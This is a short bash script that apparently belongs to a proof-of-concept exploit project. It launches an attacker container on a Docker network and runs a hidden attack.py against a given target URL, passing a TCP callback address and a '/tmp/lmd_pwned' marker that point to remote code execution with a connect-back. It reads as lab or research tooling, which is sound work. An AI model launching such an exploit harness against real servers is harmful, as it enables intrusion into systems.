#!/usr/bin/env bash
# Run the attacker in a container on the docker bridge, as a separate host.
# Usage: attack-remote.sh http://172.17.0.1:23338
set -euo pipefail
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
TARGET_URL="${1:?usage: attack-remote.sh http://<server-ip>:<port>}"
NETWORK="${NETWORK:-lmdnet}"
NAME="lmd-attacker-$$"

docker network inspect "$NETWORK" >/dev/null 2>&1 || docker network create "$NETWORK" >/dev/null

cleanup() { docker rm -f "$NAME" >/dev/null 2>&1 || true; }
trap cleanup EXIT

docker run -d --name "$NAME" --network "$NETWORK" python:3.12-slim sleep 600 >/dev/null
CALLBACK_IP="$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' "$NAME")"
echo "attacker container: $NAME ip=$CALLBACK_IP network=$NETWORK"

docker exec "$NAME" pip install -q pyzmq requests
docker cp "$ROOT/pocs/attack.py" "$NAME:/attack.py"
docker exec \
  -e LMD_TARGET="$TARGET_URL" \
  -e LMD_CALLBACK="tcp://$CALLBACK_IP:5557" \
  -e LMD_MARKER="${LMD_MARKER:-/tmp/lmd_pwned}" \
  -e LMD_NO_LOCAL_CHECK=1 \
  "$NAME" python /attack.py
